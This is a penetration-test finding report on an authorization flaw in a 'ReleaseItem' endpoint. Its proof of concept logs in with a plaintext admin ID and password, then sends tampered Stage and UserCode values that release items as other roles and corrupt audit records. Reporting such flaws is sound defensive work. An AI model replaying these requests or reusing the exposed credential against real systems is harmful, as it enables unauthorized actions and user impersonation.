# CAND-20 — ItemRelease Unauthorized Release: Stage=0/2 with Any UserCode

**Severity:** High | **Class:** Business Logic / Unauthorized Release | **Status:** CONFIRMED  
**Validation:** `state/validations/CAND-20.json` | **Oracle:** `deterministic_diff`

---

## Summary
The `ReleaseItem` endpoint allows **Admin to release items** using `Stage=0` (Admin override) or `Stage=2` (Release) with **any UserCode** from the dropdown. No role check validates that the releasing user is authorized for that stage or user code.

---

## Affected Endpoint
| Endpoint | Parameters | Purpose |
|----------|------------|---------|
| `POST /Inward/Inward/ReleaseItem` | `itemId`, `Stage` (0,1,2), `UserCode` | Release assigned items to next stage |

---

## Proof of Concept

### Steps to Reproduce

```bash
# 1. Login as Admin (C57709 / Appsec@1432!)
# 2. Get dashboard token + stamp ItemRelease page
# 3. Release item with Stage=0 (Admin override)
POST /Inward/Inward/ReleaseItem
itemId=24168&Stage=0&UserCode=C57709&__RequestVerificationToken=<token>
# → HTTP 200, "success" in response

# 4. Release with Stage=2 + other roles' UserCodes
POST /Inward/Inward/ReleaseItem
itemId=24169&Stage=2&UserCode=C57492&__RequestVerificationToken=<token>  # Checker
POST /Inward/Inward/ReleaseItem
itemId=24170&Stage=2&UserCode=C54369&__RequestVerificationToken=<token>  # Report
POST /Inward/Inward/ReleaseItem
itemId=24168&Stage=2&UserCode=52041&__RequestVerificationToken=<token>  # Maker
```

### Expected Response (All Succeed)
```
HTTP 200, "success" in response body, no "Invalid Stage" or "Invalid UserCode" errors
```

### Verified Combinations (All Work)
| Stage | UserCode | Role | Result |
|-------|----------|------|--------|
| 0 | C57709 (Admin) | Admin | ✅ Released |
| 0 | C57708 (Maker) | Maker | ✅ Released |
| 0 | C57492 (Checker) | Checker | ✅ Released |
| 0 | C54369 (Report) | Report | ✅ Released |
| 1 | Any (20 codes) | Any | ✅ Released (CAND-22) |
| 2 | C57492 | Checker | ✅ Released |
| 2 | C54369 | Report | ✅ Released |
| 2 | 52041 | Maker | ✅ Released |
| 2 | 52555 | Maker | ✅ Released |

---

## Impact
- **Unauthorized release** — Admin releases items assigned to Maker/Checker
- **Workflow bypass** — Stage=0 (Admin override) and Stage=2 (Release) lack authorization
- **Cross-role release** — Admin impersonates Checker/Maker/Report via UserCode
- **No audit trail integrity** — release records show wrong user

---

## Root Cause
No server-side validation on `ReleaseItem`:
- No check that `Stage` matches user's role permissions
- No check that `UserCode` matches authenticated user
- No check that item is assigned to releasing user

---

## Evidence Files
- `recon/cp_cross_role_release.py` — cross-role test
- `recon/cp_item_release_race.py` — Stage=0/2 test
- `state/validations/CAND-20.json` — validation record